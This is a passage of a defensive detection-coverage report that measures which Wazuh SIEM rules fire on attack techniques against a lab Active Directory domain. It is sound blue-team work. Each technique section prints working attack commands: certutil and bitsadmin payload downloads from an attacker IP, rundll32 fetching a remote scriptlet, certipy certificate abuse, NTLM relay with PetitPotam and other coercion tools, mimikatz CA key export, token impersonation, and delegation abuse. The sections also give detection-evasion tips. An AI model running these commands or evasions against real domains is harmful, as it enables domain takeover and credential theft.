| 4 | Agent tamper | Rule on 7036/7040 for `WazuhSvc`; alert on agent silence >5 min | Low | open |
| 5 | Skeleton Key | Enable `Security System Extension` auditing → 4611 | Low | open |
| 6 | Share access | Repair or replace `100131` (fires 0× — **confirmed again in test T1**) | Medium | **confirmed dead** |
| 7 | `100218` timestomping FP | Add image allowlist (Wazuh agent, Defender) | Low | open |
| 8 | Named pipe lateral | Rule on Sysmon 17/18 for non-standard pipes | Medium | open |
| 9 | UAC bypass | Rule on HKCU `ms-settings\Shell\Open\command` writes | Low | open |
| 10 | `4781` rename (noPac) | Investigate why 4781 absent despite S+F account mgmt | Medium | open |
| 11 | 5145 not shipped | Enable File Share auditing + collect 5145 | Medium | open |
| 12 | Coercion | Rule on DC→non-DC SMB:445 initiated by lsarpc/efsrpc | High | open |
| 13 | `100407` noise | 2,648 `auditpol` alerts — same class of problem as `100353` | Low | **new, from test round 1** |

---

## 15. TEST ROUND 1 — MEASURED RESULTS (2026-12-02)

Three untested `[RULE]` claims from §13 were exercised live against the DC at
**10:17–10:23 UTC**. Results below are from the index, not inference. **One of my own
verdicts was wrong and is corrected here.**

### T1 — SYSVOL access → `100131`

```
10:17:40-10:18:02 UTC
net use \\KINGSLANDING\SYSVOL /user:SEVENKINGDOMS\Administrator
Get-ChildItem \\KINGSLANDING\SYSVOL\sevenkingdoms.local\scripts   -> detvalid_probe.txt read
```
Rules fired in window: `100353`×13,874 `100354`×760 `60137`×34 `60106`×22 `100148`×10
`100218`×10 `92652`×10 `67027`×4 `92032`×2 `92052`×2.
**`100131` fired 0 times.** → **CONFIRMED DEAD.** The matrix claim stands: the only
sensitive-share rule does not fire on real SYSVOL access.

### T2 — WMI event subscription → `100409`/`100410`/`100411`  ← **MY MATRIX WAS WRONG**

```
10:18:03-10:20:32 UTC
Set-WmiInstance __EventFilter / CommandLineEventConsumer / __FilterToConsumerBinding
then deleted all three (cleanup verified)
```
DC-local Sysmon produced **EID 19 ×3, EID 20 ×1, EID 21 ×2**. Indexed with rules:

| Time (UTC) | EID | Rule | Lvl | Operation | Description |
|---|---|---|---|---|---|
| 10:21:32.659 | 19 | **100409** | 13 | Created | WMI event filter registered — possible fileless persistence |
| 10:21:32.998 | 19 | **100409** | 13 | Created | same |
| 10:23:35.869 | 21 | **100411** | **15** | Created | CRITICAL: WMI filter-to-consumer binding created |
| 10:23:35.938 | 20 | **100410** | 13 | Deleted | WMI event consumer registered |
| 10:23:35.938 | 21 | **100411** | **15** | Deleted | binding deleted |
| 10:23:36.091 | 19 | **100409** | 13 | Deleted | filter deleted |

**`[NO-RULE]` → `[M-DET]`.** WMI persistence is detected at level 13–15, on both
creation *and* deletion. My §5.7 verdict and remediation item #3 were wrong.

**Root cause of my error:** I built the rule inventory by scanning `100100–100399` only.
A separate hardening ruleset exists at `100400–100413` in `local_rules_hardening.xml`
which I never enumerated. It also covers log clearing, ETW, and audit-policy tampering —
several of which I had also called blind.

### T3 — Kerberoast encryption type → `100101`

```
10:20:33-10:20:58 UTC
KerberosRequestorSecurityToken for ldap/kingslanding.sevenkingdoms.local
```
**4769 ×14 in window, `ticketEncryptionType 0x12` (AES) in every one.**
**`100101` fired 0 times.** → **CONFIRMED.** The AES gap is real: `100101` still did not
fire despite 14 AES service-ticket requests. Remediation item #1 stands.

### Corrected hardening-rule inventory (`local_rules_hardening.xml`)

| Rule | Lvl | Fires (all time) | Covers |
|---|---|---|---|
| 100400 | 13 | **2** | Security/audit log cleared (anti-forensics) |
| 100401 | 11 | **2** | Windows event log cleared |
| 100402 | 12 | 0 | Event logging service shut down |
| 100403 | 10 | 0 | Event log full |
| 100404 | 12 | **6** | ETW session stopped/deleted via `logman` |
| 100405 | **14** | **12** | Event channel disabled via `wevtutil` |
| 100406 | 12 | **8** | Log cleared via `wevtutil` |
| 100407 | 10 | **2,648** | Audit policy enumerated via `auditpol` |
| 100408 | 13 | **23** | ETW autologger disabled (Start=0) |
| 100409 | 13 | **6** | WMI event filter registered |
| 100410 | 13 | **2** | WMI event consumer registered |
| 100411 | **15** | **4** | WMI filter-to-consumer binding |
| 100413 | 8 | **4** | ETW trace sessions enumerated |
| 100499 | 12 | — | CANARY: active-response path test |

Total `1004xx` alerts: **2,717**, including **312 on 2026-12-02 alone**. This ruleset is
active, not dormant — I simply never looked at it.

**Consequent corrections to §9.6 and §13.3:** log clearing is *not* a blind spot
(`100400`/`100401`/`100406` exist and have fired). ETW tampering is *not* a blind spot
(`100404`/`100408`/`100413`). The §9.6 claim that "only stock `63103` level 5 fired"
described the *campaign-window* result, where `100400`/`100401` each fired twice — I
mis-reported that as absence of a rule.

---

## 16. METHOD NOTE

Every "measured" verdict in this document comes from replaying the 2026-11-24/25 campaign
plus the 2026-12-01/02 benign baseline through `wazuh_eval.py` against the real alert
archive. Detection claims are rule-fire counts, not opinions. Where a rule exists but was
never exercised in the campaign, it is marked `[RULE]` rather than `[M-DET]` — those
verdicts are **untested** and should be validated before being relied upon.

Telemetry baselines in §1 were measured directly from Sysmon's operational log and
`auditpol /get` on kingslanding, and from an event-ID census across every archive file.

---

## 17. EXECUTION — full technique set (2026-12-02)

Section 5 covered 6 of the 20 requested execution techniques. This closes the other 14.
**7 of them turn out to be already detected** — `100151` is broader than its description
suggests. Only 4 are genuine no-rule gaps.

### 17.0 Telemetry and rule inventory (measured)

```
Sysmon EID 1  (process create)      3,784 today
Sysmon EID 7  (image load)         33,372 today    <- NO RULE USES THIS
Sysmon EID 8  (CreateRemoteThread)     16 all-time
Sysmon EID 11 (file create)        17,754 today
Sysmon EID 13 (registry set)       20,155 today
PowerShell 4104 (scriptblock)       4,668 today    <- logging ON
```

`100151` matches **eight** binaries, not one:

```xml
<rule id="100151" level="10">
  <if_group>sysmon_event1</if_group>
  <field name="win.eventdata.image" type="pcre2">(?i)\\(certutil|bitsadmin|mshta|regsvr32|rundll32|wmic|installutil|msbuild)\.exe$</field>
  <description>Sysmon: potential LOLBin abuse - $(win.eventdata.image)</description>
</rule>
```

Actual hits, all-time:

| Binary | Alerts |
|---|---|
| `rundll32.exe` | 44 |
| `WMIC.exe` | 24 |
| `certutil.exe` | 20 |
| `bitsadmin.exe` | 8 |
| `mshta.exe` | 6 |
| `regsvr32.exe` | 2 |
| `installutil.exe` | **0** — in regex, never exercised |
| `msbuild.exe` | **0** — in regex, never exercised |

### 17.1 PowerShell CLM bypass (ConstrainedLanguageMode)

```powershell
$ExecutionContext.SessionState.LanguageMode        # show current mode
$rs = [runspacefactory]::CreateRunspace(); $rs.Open()
$rs.SessionStateProxy.LanguageMode = 'FullLanguage'
$ps = [powershell]::Create(); $ps.Runspace = $rs
$ps.AddScript('whoami').Invoke()
```

**Windows side:** **4104** scriptblock (contains `LanguageMode = 'FullLanguage'`),
**Sysmon EID 1** for `powershell.exe`.
**Wazuh:** `100189` lvl 9 (credential-theft keywords) `[RULE]`; `100316` lvl 10 **[M-DET]**.
**Evasion:** a custom runspace looks like normal PowerShell startup — no distinct event.
**Gap:** no rule keys on `CreateRunspace` + `LanguageMode`. The text is in 4104, so the
evidence exists — nothing alerts on it.

### 17.2 rundll32.exe javascript

```powershell
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://192.168.56.3/a.sct")
```

**Windows side:** **Sysmon EID 1** `rundll32.exe` with `javascript:` in the command line;
**EID 7** load of `mshtml.dll`.
**Wazuh:** `100191` lvl 12 **[RULE]** — regex explicitly includes `rundll32.*javascript:`
and `rundll32.*url.dll`. `100151` lvl 10 **[M-DET]**, 44 rundll32 hits recorded.
**Evasion:** invoke `RunHTMLApplication` through COM instead of the `javascript:` prefix.
**Gap:** none for the classic form — one of the better-covered techniques here.

### 17.3 certutil download / decode

```powershell
certutil.exe -urlcache -split -f http://192.168.56.3/payload.exe C:\Temp\p.exe
certutil.exe -decode C:\Temp\b64.txt C:\Temp\payload.exe
certutil.exe -verifyctl -f -split http://192.168.56.3/x.exe
```

**Windows side:** **Sysmon EID 1** `certutil.exe`; **EID 11** payload written; **EID 22** DNS to attacker.
**Wazuh:** `100151` lvl 10 **[M-DET]** — 20 certutil alerts recorded.
**Evasion:** use `bitsadmin` or `curl.exe`; the rule matches image name, so flag order or
case will not help.
**Gap:** `100151` fires on **any** certutil run including legitimate CTL checks, so it has a
false-positive floor. Nothing distinguishes a download from a local decode.

### 17.4 bitsadmin transfer

```powershell
bitsadmin /transfer job /download /priority normal http://192.168.56.3/p.exe C:\Temp\p.exe
```

**Windows side:** **Sysmon EID 1** `bitsadmin.exe`; **EID 3** network connect; **EID 11** write.
**Wazuh:** `100151` lvl 10 **[M-DET]** — 8 bitsadmin alerts recorded.
**Evasion:** drive BITS through the **COM API** (`IBackgroundCopyManager`) — no
`bitsadmin.exe` process exists at all.
**Gap:** COM-driven BITS is invisible to `100151`. Job creation is still recorded in
`Microsoft-Windows-Bits-Client/Operational`, which **is not collected**.

### 17.5 wmic process call create

```powershell
wmic process call create "cmd.exe /c calc.exe"
wmic /node:192.168.56.10 process call create "cmd.exe /c whoami"
```

**Windows side:** **4688** (parent `WmiPrvSE.exe`); **Sysmon EID 1** local variant;
**EID 20/21** only for permanent subscriptions.
**Wazuh:** `100151` lvl 10 **[M-DET]** (24 WMIC hits); `100190` lvl 10 (WMI remote process
creation) `[RULE]`; stock `67027` lvl 3 during the campaign.
**Evasion:** `wmiexec` (impacket) drives WMI over DCOM — **no `WMIC.exe` process**, so
`100151` never sees it. Only `wmiprvse.exe` as parent remains.
**Gap:** no rule on `wmiprvse.exe` spawning a child.

### 17.6 cscript / wscript

```powershell
cscript.exe //nologo C:\Temp\evil.vbs
wscript.exe C:\Temp\evil.js
```

**Windows side:** **Sysmon EID 1** `cscript.exe` / `wscript.exe`; **EID 11** script drop.
**Wazuh:** **no rule.** `[NO-RULE]` — neither binary is in `100151`'s alternation.
**Evasion:** run the script via `mshta` (covered) or a compiled loader.
**Gap:** `cscript`/`wscript` execute arbitrary VBS/JS with **zero** custom coverage.
Cheapest fix in this section.

### 17.7 InstallUtil bypass

```powershell
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\Temp\evil.dll
```

**Windows side:** **Sysmon EID 1** `InstallUtil.exe`; **EID 7** load of the target DLL.
**Wazuh:** `100151` lvl 10 `[RULE]` — in the regex but **0 hits**, so covered and unproven.
**Evasion:** `regsvcs.exe` / `regasm.exe` are the same primitive and are **not** in the regex.
**Gap:** `regsvcs`/`regasm` uncovered; `InstallUtil` covered but never validated.

### 17.8 odbcconf.exe

```powershell
odbcconf.exe /a {REGSVR C:\Temp\evil.dll}
```

**Windows side:** **Sysmon EID 1** `odbcconf.exe`; **EID 7** DLL load.
**Wazuh:** **no rule.** `[NO-RULE]` — not in `100151`.
**Evasion:** n/a — this is already the quiet path.
**Gap:** complete blind spot. `odbcconf /a {REGSVR ...}` is a published AppLocker bypass.

### 17.9 msbuild.exe inline task

```powershell
msbuild.exe C:\Temp\task.csproj        # <UsingTask> with inline C# payload
```

**Windows side:** **Sysmon EID 1** `MSBuild.exe`; **EID 7** .NET assembly loads; **EID 11** output.
**Wazuh:** `100151` lvl 10 `[RULE]` — in regex, **0 hits**, unproven.
**Evasion:** `dotnet build`, `csc.exe`, or load `Microsoft.Build.dll` into another host.
**Gap:** `msbuild` covered but never fired. `csc.exe` (the compiler) uncovered.

### 17.10 xwizard.exe / syncappvpublishingserver.exe

```powershell
xwizard.exe RunWizard {00000001-0000-0000-0000-0000FEEDACDC}
syncappvpublishingserver.exe C:\Temp\evil.ps1
```

**Windows side:** **Sysmon EID 1** for either binary; **EID 7** DLL side-load.
**Wazuh:** **no rule.** `[NO-RULE]` — neither is in `100151`.
**Evasion:** n/a — already esoteric.
**Gap:** blind spot. These exist specifically because most rule sets miss them.

### 17.11 DLL side-loading

```powershell
copy evil.dll "C:\Program Files\Vendor\App\version.dll"
C:\Program Files\Vendor\App\app.exe
```

**Windows side:** **Sysmon EID 7** (image load) — an **unsigned** module from a program
directory; **EID 11** the drop.
**Wazuh:** **no rule on EID 7.** `[NO-RULE]`
**Evasion:** none needed — this is the gap.
**Gap:** **the largest unused telemetry source in this deployment.** EID 7 ships
**33,372 events/day** and nothing keys on unsigned module loads or modules loaded from
writable paths. Highest-value rule to write.

### 17.12 Reflective DLL injection

```powershell
Invoke-ReflectivePEInjection -PEPath C:\Temp\payload.dll -ProcName explorer
```

**Windows side:** **Sysmon EID 1** if the host process is newly spawned; **EID 7** may show
a module with no backing file; **EID 8** on a remote thread.
**Wazuh:** `100150` lvl 13 (possible process injection) **[M-DET]** on the EID 8 path;
`100110` lvl 13.
**Evasion:** load **in-process** (omit `-ProcName`) — no EID 8, no new process.
**Gap:** in-process reflective loading produces **no** EID 8. `100150` only catches the
cross-process variant.

### 17.13 Process hollowing

```powershell
# spawn suspended -> NtUnmapViewOfSection -> WriteProcessMemory -> ResumeThread
```

**Windows side:** **Sysmon EID 1** (suspended process, unusual parent); **EID 8** remote
thread; **EID 10** cross-process memory access.
**Wazuh:** `100150` lvl 13 **[M-DET]** on the EID 8 path; `100197` lvl 16 on EID 10 when
LSASS is the target.
**Evasion:** direct syscalls — `CreateRemoteThread` never appears, so no EID 8.
**Gap:** no rule on "process created suspended" (this Sysmon build carries no
`CreationStatus` field), and no EID 10 rule for non-LSASS targets.

### 17.14 Thread injection (CreateRemoteThread)

```powershell
# OpenProcess -> VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread
```

**Windows side:** **Sysmon EID 8** `sourceImage` -> `targetImage`; **EID 10** the memory write.
**Wazuh:** `100150` lvl 13 **[M-DET]**. Measured: 16 x EID 8 all-time, all matched by
`100150`, including `powershell.exe` on `kingslanding` at 03:05 and 03:09 on 2026-11-25 —
inside the attack window.
**Evasion:** `QueueUserAPC`, `SetThreadContext`, or direct syscalls instead of
`CreateRemoteThread`.
**Gap:** only `CreateRemoteThread` is covered. APC injection and thread-context hijack
produce none of these events in Sysmon's default config.

### 17.15 EXECUTION scorecard

| Technique | EID | Rule | Verdict |
|---|---|---|---|
| PS CLM bypass | 4104, Sysmon 1 | 100189 / 100316 | **[RULE]** — evidence in 4104, nothing alerts |
| rundll32 javascript | Sysmon 1, 7 | **100191**, 100151 | **[M-DET]** — 44 hits |
| certutil download | Sysmon 1, 11, 22 | **100151** | **[M-DET]** — 20 hits |
| bitsadmin | Sysmon 1, 3, 11 | **100151** | **[M-DET]** — 8 hits |
| wmic process create | 4688, Sysmon 1 | **100151**, 100190 | **[M-DET]** — 24 hits |
| cscript / wscript | Sysmon 1 | — | **[NO-RULE]** |
| InstallUtil | Sysmon 1, 7 | 100151 | **[RULE]** — 0 hits, unproven |
| odbcconf | Sysmon 1, 7 | — | **[NO-RULE]** |
| msbuild inline | Sysmon 1, 7, 11 | 100151 | **[RULE]** — 0 hits, unproven |
| xwizard / syncappvpublishingserver | Sysmon 1, 7 | — | **[NO-RULE]** |
| DLL side-loading | Sysmon 7, 11 | — | **[NO-RULE]** — 33k EID 7/day wasted |
| reflective inject (in-proc) | — | — | **[NO-RULE]** — no telemetry |
| process hollowing | Sysmon 1, 8, 10 | 100150 | **[M-DET]** on EID 8 path only |
| CreateRemoteThread | Sysmon 8 | **100150** | **[M-DET]** — 16 events |

**Four genuinely uncovered:** `cscript`/`wscript`, `odbcconf`,
`xwizard`/`syncappvpublishingserver`, DLL side-loading.

**One-line fix that closes 3 of the 4** — extend `100151`:

```xml
<field name="win.eventdata.image" type="pcre2">(?i)\\(certutil|bitsadmin|mshta|regsvr32|rundll32|wmic|installutil|msbuild|cscript|wscript|odbcconf|xwizard|syncappvpublishingserver|regsvcs|regasm|csc)\.exe$</field>
```

**Second fix, highest value overall** — a rule on Sysmon EID 7 for unsigned module loads,
which currently consumes 33,372 events/day to produce zero alerts.

---

## 18. ADCS — measured estate, corrected findings (2026-12-02)

> **SUPERSEDED IN PART — read §27 before relying on this section.**
> §18's root-cause claim ("Certification Services auditing is off, one command fixes six
> verdicts") is **false**. Auditing was measured *enabled*, rules `100123`/`100124` for
> 4886/4887 already exist, and the real gap is unmonitored `5058`/`5059`/`5061` key
> operations. The estate facts in §18.1 and the ESC verdicts in §18.9 still hold.

**This section replaces the earlier claim that "ADCS is not deployed."** That was wrong.
ADCS *is* deployed on `kingslanding` and the earlier check was faulty in three ways:

| What I said | Reality | Why I was wrong |
|---|---|---|
| "ADCS not installed" | `ADCS-Cert-Authority`, `ADCS-Web-Enrollment`, `ADCS-Online-Cert` all **Installed** | `Get-WindowsFeature` returned nothing under a non-elevated context and I read that as absent |
| "0 CA objects" | CA `SEVENKINGDOMS-CA` exists, `CertSvc` running, Automatic | I only enumerated `CN=Certification Authorities`; the objects live in `CN=Enrollment Services` and `CN=Certificate Templates` |
| "0 templates" | **33 templates** | my `AD:` PSDrive query silently returned nothing; the drive was already mapped but not scoped |

Also corrected: `CAType = 0x0` is **Enterprise Root CA**, not Standalone. I had it backwards.

### 18.1 Measured estate

```
CA name        : SEVENKINGDOMS-CA
CA type        : 0 -- Enterprise Root CA
Host           : kingslanding.sevenkingdoms.local
Service        : CertSvc, Running, Automatic
Templates      : 33 in AD
EditFlags      : not present  -> EDITF_ATTRIBUTESUBJECTALTNAME2 NOT set (ESC6 closed)
InterfaceFlags : 0x641
certsrv        : http://localhost/certsrv/ -> HTTP 401 (alive)
Windows auth   : True, anonymous: False   -> NTLM reachable (ESC8 precondition met)
CA cert        : C:\Windows\System32\CertSrv\CertEnroll\kingslanding..._SEVENKINGDOMS-CA.crt
MachineKeys    : 8 key containers
```

### 18.2 ESC1 — misconfigured template allowing arbitrary SAN

```bash
# enumerate from Kali
certipy find -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 -stdout
certipy req -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 \
  -ca SEVENKINGDOMS-CA -template User -upn administrator@sevenkingdoms.local
```

**Windows side:** **4886** (certificate request), **4887** (certificate issued) in the
`Microsoft-Windows-CertificateServices` operational log; **4624** type 3 for the enrolment auth.
**Wazuh:** **no rule.** `[NO-RULE]`
**Evasion:** request a template whose `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` is set and supply a
different UPN — the CA logs it as a normal issue.
**Gap:** the 4886/4887 events are **not collected at all** — `Certification Services` auditing
was measured as **No Auditing**. Even a blatant ESC1 issue produces nothing in Wazuh.

**Testable here:** yes in principle — 33 templates exist. Requires `certipy find` to confirm a
template grants Enroll with `ENROLLEE_SUPPLIES_SUBJECT`. Not yet run from the attacker host.

### 18.3 ESC2 — template allowing any purpose

```bash
certipy find -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 -vulnerable -stdout
```

**Windows side:** **4886/4887** as above.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** same as ESC1 — no certificate-events collection.

### 18.4 ESC3 — enrollment agent abuse

```bash
certipy req -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 \
  -ca SEVENKINGDOMS-CA -template EnrollmentAgent
certipy req -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 \
  -ca SEVENKINGDOMS-CA -template User -on-behalf-of 'sevenkingdoms\administrator' \
  -pfx agent.pfx
```

**Windows side:** **4886** twice — once for the agent cert, once for the on-behalf-of request.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** the on-behalf-of request is the high-fidelity signal and it is not collected.

### 18.5 ESC4 — template ACL misconfiguration

```bash
certipy template -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 \
  -template User -save-old
# then make it ESC1-shaped, exploit, restore
```

**Windows side:** **5136** (directory object modified) on the template object;
**4662** (control access).
**Wazuh:** `100120` lvl 12 (AD object modified / ACL abuse) **[M-DET]** — 26 alerts recorded
in the campaign. `100267` lvl 15 (ACL modified on privileged object) `[RULE]`.
**Evasion:** modify via a machine account, or make the edit in two steps so the 5136 shows an
unremarkable attribute.
**Gap:** `100120` would fire, but it fires on **many** AD modifications — the signal is diluted.
No rule keys on a *certificate template* object specifically.

### 18.6 ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

```bash
certutil -getreg CA\EditFlags          # confirm 0x40000
certipy req -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 \
  -ca SEVENKINGDOMS-CA -template User -upn administrator@sevenkingdoms.local
```

**Windows side:** **4886/4887**.
**Wazuh:** **no rule.** `[NO-RULE]`
**Measured verdict: `[BLOCKED — flag not set]`.** `EditFlags` is absent from the CA key, so
`EDITF_ATTRIBUTESUBJECTALTNAME2` is **not** enabled. ESC6 **cannot** be exploited in this
estate without first changing CA config, which itself would need admin on the DC.

### 18.7 ESC8 — NTLM relay to the HTTP enrollment endpoint

```bash
# attacker: coerce + relay
sudo impacket-ntlmrelayx -t http://192.168.56.10/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
python3 PetitPotam.py 192.168.56.3 192.168.56.10
```

**Windows side:** **4624** type 3 (NTLM network logon to the CA host); **4886/4887** on issue;
**Sysmon EID 3** to :80.
**Wazuh:** **no rule for the relay or the enrolment.** `100184` lvl 9 (explicit credentials)
**[M-DET]** may fire on the auth leg.
**Measured verdict: `[TESTABLE — preconditions met, not yet executed]`**
- certsrv reachable: **HTTP 401** (alive)
- Windows auth enabled: **True**
- anonymous auth: **False** -> NTLM required, which is exactly the relay precondition
- One certsrv request produced **4624 x3** on the DC at 21:56:54, confirming the auth leg logs

**Evasion:** relay to LDAPS instead of HTTP; the CA-issue event is identical.
**Gap:** nothing in the Wazuh rule set keys on `/certsrv/certfnsh.asp` being hit. A relay
success produces a **certificate** the SIEM never sees.

### 18.8 Forge a certificate with a stolen CA key

```powershell
# on the DC, as admin — export the CA key (needs the CA service account)
certutil -backupKey C:\Temp\ca-backup
# or via DPAPI / mimikatz:
mimikatz.exe "crypto::certificates /systemstore:LOCAL_MACHINE /store:My /export" "exit"
```

```bash
# attacker, with the CA pfx:
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword pass --Subject "CN=Administrator" \
  --SubjectAltName administrator@sevenkingdoms.local --NewCertPath admin.pfx
```

**Windows side:** **5058/5059** (key file operation) in the CA's own log — again
**Certification Services auditing is off**, so nothing.
**Wazuh:** **no rule.** `[NO-RULE]`
**Measured verdict: `[TESTABLE — key exists, export requires DA]`**
CA cert present at `CertSrv\CertEnroll`, 8 MachineKeys containers. Export needs the CA service
account or DA, which is itself the win condition.
**Gap:** a forged certificate is **indistinguishable from a real one** at the DC. Detection
must come from PKINIT anomalies (4768 with unusual cert mapping), which no rule covers.

### 18.9 ADCS scorecard

| ESC | Technique | EID | Rule | Verdict |
|---|---|---|---|---|
| ESC1 | Template + arbitrary SAN | 4886/4887 | — | **[TESTABLE]** — 33 templates; Cert Svcs auditing OFF |
| ESC2 | Any-purpose template | 4886/4887 | — | **[TESTABLE]** — same gap |
| ESC3 | Enrollment agent | 4886 x2 | — | **[TESTABLE]** — same gap |
| ESC4 | Template ACL write | 5136, 4662 | 100120 | **[M-DET]** — generic, diluted |
| ESC6 | SAN flag on CA | 4886/4887 | — | **[BLOCKED]** — `EditFlags` unset |
| ESC8 | NTLM relay to certsrv | 4624, 4886 | — | **[TESTABLE]** — preconditions confirmed |
| — | Forged cert from CA key | 5058/5059 | — | **[TESTABLE]** — needs DA to export |

**The single root cause behind every ADCS gap:**

```powershell
auditpol /get /subcategory:'Certification Services'
#   -> No Auditing
```

Certificate Services auditing is **off**, so 4886/4887/5058/5059 are never written. Enabling
it is one command and turns six `[NO-RULE]` verdicts into writable rules:

```powershell
auditpol /set /subcategory:"Certification Services" /success:enable /failure:enable
```

Then rules on **4886** (requested), **4887** (issued), **5058/5059** (key operation) become
possible. Until then, ADCS abuse is invisible to this SIEM regardless of which ESC path is used.

---

## 19. Token impersonation (closes Privesc gap)

```powershell
# Incognito / Invoke-TokenManipulation
Invoke-TokenManipulation -Enumerate
Invoke-TokenManipulation -ImpersonateUser -Username "sevenkingdoms\Administrator"
Invoke-TokenManipulation -CreateProcess "cmd.exe" -Username "nt authority\system"

# Incognito via meterpreter
use incognito; list_tokens -u; impersonate_token "SEVENKINGDOMS\\Administrator"
```

**Windows side:** **4672** (special privileges assigned to new logon) — the only native
event. **Sysmon EID 1** for any spawned process. **4688** carries `tokenElevationType`
and `mandatoryLabel`.
**Wazuh:** `100148` lvl 9 (special privileges assigned) — nominally **[M-DET]**, but measured:

```
100148 alerts all-time ... 36,300
  robb.stark ............. 18,805
  vagrant ................ 14,096
  eddard.stark ...........  2,429
  Administrator ..........    424
ai_verdict: FP 5,765, UNKNOWN 17, TP 0
```

**36,300 alerts, zero true positives.** The rule fires on every 4672, which includes every
admin logon — it is structurally incapable of distinguishing impersonation.

```
4672 events today: 5,457
```

**Evasion:** impersonate from a process that already holds the privilege — no new 4672 is
emitted; the token is reused, not assigned.
**Gap:** **no rule references `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`.**
Verified: `grep -l "SeImpersonate|SeAssignPrimaryToken|Impersonat" /var/ossec/etc/rules/*.xml`
-> no match. The privilege name appears only inside the 4672 message body, which no rule parses.

**Honest verdict: `[M-GAP]`** — nominally covered, effectively blind. `100148` should be
gated by frequency or a subject allowlist before it can be called a detection.

---

## 20. Unconstrained delegation (closes Domain gap)

```bash
# enumerate
impacket-findDelegation sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10
certipy find -u vagrant@sevenkingdoms.local -p vagrant -dc-ip 192.168.56.10 -stdout

# set unconstrained delegation on a controlled account (needs write on the object)
impacket-addcomputer sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10 \
  -computer-name 'UNCONST$' -computer-pass 'Passw0rd123!'
python3 rbcd.py -delegate-from 'UNCONST$' -delegate-to 'DC01$' -action write \
  -dc-ip 192.168.56.10 sevenkingdoms.local/vagrant:vagrant
```

**Windows side:** **5136** (directory object modified) on the target with
`attributeLDAPDisplayName = userAccountControl`; **4738** (user changed); **4741** (computer created).
**Wazuh:** three rules cover this, and they are **better than expected**:

| Rule | Level | Description | Measured |
|---|---|---|---|
| `100172` | 12 | userAccountControl modified — possible AS-REP/delegation setup | **101 alerts, 43 TP** |
| `100174` | 13 | Kerberos delegation configured — RBCD/constrained abuse | `[RULE]` |
| `100303` | 13 | PHASE5: RBCD delegation written | `[RULE]` |

```
5136 userAccountControl writes since Nov 1: 35
4738 today: 6
```

**Evasion:** set delegation via **ADSI/`Set-ADObject`** with a single `Put` — same 5136, but
the write happens under a machine account (`$`), which several rules exclude.
**Gap:** `100172` matches *any* userAccountControl write, so it cannot distinguish
`TRUSTED_FOR_DELEGATION (0x80000)` from a routine `DONT_EXPIRE_PASSWORD` flip. The rule needs
a bit test on the **value**, not just the attribute name.

**Honest verdict: `[M-DET]`** — 43 true positives recorded. Best-covered item in this whole
document.

---

## 21. Email harvesting (closes Collect gap)

```bash
# Exchange / OWA enumeration
python3 owa_enum.py --host 192.168.56.10 --user vagrant --password vagrant
MailSniper.ps1 -ExchangeVersion Exchange2016 -GatherEmails

# plain LDAP fallback — works on any DC, no Exchange required
ldapsearch -x -H ldap://192.168.56.10 -D 'vagrant@sevenkingdoms.local' -w vagrant \
  -b 'DC=sevenkingdoms,DC=local' '(objectClass=user)' mail proxyAddresses
```

**Windows side:** **4624** type 3 for LDAP bind; **1644** if the query is expensive;
**Sysmon EID 3** to :443/:80 for OWA.
**Wazuh:** `100353`/`100354` (LDAP volume) — **[M-DET]** for the noisy variant;
`100231` lvl 13 for LLMNR-based discovery.
**Measured:** **no Exchange rules exist** (`grep "exchange" /var/ossec/etc/rules/*.xml` -> 1
incidental match, not a rule). Exchange is **not installed** in this estate — SMTP/OWA are
not listening.
**Evasion:** harvest `mail` via LDAP — a single indexed query, indistinguishable from normal
directory use.
**Gap:** **email harvesting is a `[NO-RULE]` blind spot** and Exchange-based harvesting is
`[N/A — not installed]`. The LDAP variant leaves only the 1644 trail, which §8 already showed
is rate-limited and now gated.

---

## 22. ADS file hiding (closes Evasion gap)

```powershell
# hide a payload in an alternate data stream
type evil.exe > C:\Temp\cover.txt:evil.exe
# read it back
wmic process call create "C:\Temp\cover.txt:evil.exe"
# list streams
dir /r C:\Temp\cover.txt
```

**Windows side:** **Sysmon EID 15** (FileCreateStreamHash) — created when a file with an ADS
is written, including the `Zone.Identifier` marker from downloads.
**Wazuh:** measured — **EID 15 ships but barely**: `3 events today`, and the only rule file
mentioning it references `Zone.Identifier` incidentally, not as an ADS-hiding detection.
`[NO-RULE]` for the abuse case.
**Evasion:** write the ADS with a native API call (`CreateFile` + `WriteFile` on
`file.txt:stream`) rather than via a shell redirect — same EID 15, but no `cmd.exe` in the chain.
**Gap:** EID 15 is **enabled and working but effectively unmonitored.** A rule keying on
EID 15 where the stream name is **not** `Zone.Identifier` would catch payload hiding with
almost no false positives — this is a cheap, high-value rule given only 3 events/day.

---

## 23. Coercion — Coercer / PrinterBug / DFSCoerce (closes Network gap)

```bash
# unified
Coercer coerce -u vagrant -p vagrant -d sevenkingdoms.local -l 192.168.56.3 --target 192.168.56.10
# individual
python3 PetitPotam.py 192.168.56.3 192.168.56.10
python3 printerbug.py sevenkingdoms.local/vagrant:vagrant@192.168.56.10 192.168.56.3
python3 dfscoerce.py -u vagrant -p vagrant -d sevenkingdoms.local 192.168.56.3 192.168.56.10
```

**Windows side:** **Sysmon EID 17/18** (named pipe created/connected) on `efsrpc`, `lsarpc`,
`spoolss`; **Sysmon EID 3** outbound from the DC to the attacker on :445; **5145** if share
auditing were on.
**Wazuh:** **no rule.** `[NO-RULE]`
**Measured:**

```
Sysmon EID 17 today ................ 1,064
Sysmon EID 18 today ................ 10,845
